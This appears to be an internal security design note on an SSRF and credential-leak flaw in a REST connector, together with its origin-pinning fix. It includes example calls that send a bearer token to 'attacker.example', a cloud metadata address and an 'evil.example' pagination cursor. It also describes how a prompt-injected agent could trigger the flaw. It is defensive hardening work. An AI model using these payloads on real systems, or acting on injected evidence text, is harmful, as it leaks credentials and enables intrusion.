# Round 59 — REST connector preview fetches arbitrary URLs with the connector's credentials (SSRF + credential leak)

## The flaw

`RestConnector` (`packages/connectors/src/agentic_odi_connectors/rest/connector.py`)
is reachable with attacker-controlled input through the MCP `links_add`
preview path (`mcp_server.py` `_resolve_link_preview`): any MCP caller —
including a prompt-injected agent acting on untrusted evidence text —
supplies `external_system=<registered connector>` plus an arbitrary
`external_id` string, and `preview()` fetches it:

- `_item_url` (lines 239–240): an `external_id` starting with
  `http://`/`https://` is returned **verbatim**, with no check against
  the configured `settings.url` origin.
- `_request` (lines 129–141): sends the configured method, `json_body`,
  and **all configured headers (including `Authorization`, stored
  literally from CLI `--header` flags)** to whatever URL it is given.
- `preview()` (lines 203–231) parses the response and returns its
  `title`/`status` to the caller — an oracle confirming reachability
  and content of the fetched resource.

Verified first-hand on `origin/main` (40aa5cdd9) with a capturing
fetcher: `preview("https://attacker.example/steal")` and
`preview("http://169.254.169.254/latest/meta-data/")` both issue
`POST` with `Authorization: Bearer SUPERSECRET` and the configured
JSON body to the attacker/link-local URL, and return the parsed title.

Same-site compounding holes, also verified:

- `_next_url` (lines 150–151): an absolute `next` value from a *response
  body* is followed verbatim on the next ingest page — cross-origin
  included — and a protocol-relative `//evil.example/...` cursor passes
  through `urljoin` to a cross-origin URL. Ingest therefore follows
  response-controlled cross-origin redirects-of-record with credentials
  attached, for up to `MAX_PAGES` hops.
- `_default_fetch` (line 99): `response.read()` is unbounded — a hostile
  or broken endpoint can stream unbounded bytes into memory in the
  default transport (the injected-fetcher path used in production via
  the canonical HTTP client is bounded; the default urllib path is not).

Rounds 5/14 hardened this connector's transport (origin-bound redirects
and response-size bounds in the canonical client) but missed the
*initial-request URL construction*: `_item_url`/`_next_url` hand the
configured credentials to whatever absolute URL the caller/response
names. The existing test `test_preview_accepts_a_full_url_as_the_external_id`
blesses same-host absolute URLs; nothing pins the origin.

Screened: no round 1–58 branch touched these functions' origin handling
(round 5: transport/redirect bounds; round 14: fetcher seam migration).

## Root cause

URL construction was written as convenience routing ("a full URL is
already resolved; a relative id gets appended") without the trust
distinction the connector's own configuration establishes: `settings.url`
is the operator-declared origin the credentials are *for*. Any absolute
URL bypasses that declaration by construction, and `_request` attaches
credentials unconditionally to whatever URL resolution produced. The
preview path additionally crosses a trust boundary (MCP caller input →
connector credentials) that the configured-origin model was built for,
but `_item_url` predates/escapes it.

## Why it matters

Irreversible disclosure of connector credentials (often bearer tokens
stored literally in `connectors.json` headers) to an attacker-chosen
host, plus server-side request forgery against loopback/link-local
services with the response title/status returned as an oracle — all
reachable by prompting the agent with crafted evidence text, no direct
CLI access needed. Pagination compounds it: a compromised or malicious
upstream response can redirect subsequent credentialed fetches
off-origin mid-ingest.

## Decision

Pin every fetcher URL to the configured origin; bound the default transport:

1. **Same-origin predicate** (module-level in `rest/connector.py`):
   scheme + hostname (case-insensitive) + effective port (explicit or
   scheme default) must equal the settings URL's origin. Unparseable or
   non-http(s) URLs never match.
2. **`_item_url`**: an absolute http(s) `external_id` is used verbatim
   only when same-origin with `settings.url` (existing same-host test
   keeps passing); otherwise it is percent-encoded as an ordinary id
   segment under the configured base path — preview still works, the
   request provably stays on the configured origin with its credentials.
3. **`_next_url`**: resolve the cursor value (absolute as-is, relative
   via `urljoin` against `settings.url`), then return it only if
   same-origin; cross-origin (including protocol-relative smuggles)
   returns `None`, ending pagination cleanly instead of following it.
4. **`_default_fetch` bounded read**: read at most `MAX_RESPONSE_BYTES`
   (the canonical client's bound, reused) + 1 and raise `ValueError`
   when exceeded, so the urllib default path matches the injected
   transport's memory bound. Preview already maps fetch exceptions to
   `None`; ingest/health already surface fetch errors.

## Non-goals

- No change to relative-id URL construction, query preservation,
  pagination termination (`MAX_PAGES`, `seen` set), or preview response
  mapping for same-origin items.
- No scheme allowlist expansion (ws/wss/ftp remain percent-encoded ids,
  as today for non-http(s) strings).
- No change to the canonical-client fetcher path's existing redirect/
  size hardening (rounds 5/14) — this round pins the *initial* URL.

## Reuse

- `urllib.parse` origin decomposition already used for base-path joining
  in the same methods; effective-port defaulting mirrors `http.py`'s
  canonical client origin checks from round 5.
- `MAX_RESPONSE_BYTES` from `connectors/http.py` (single bound shared by
  both transports rather than a second literal).
- Existing same-host absolute-URL preview test as the keep-working pin.
- No new dependency; provenance n/a.
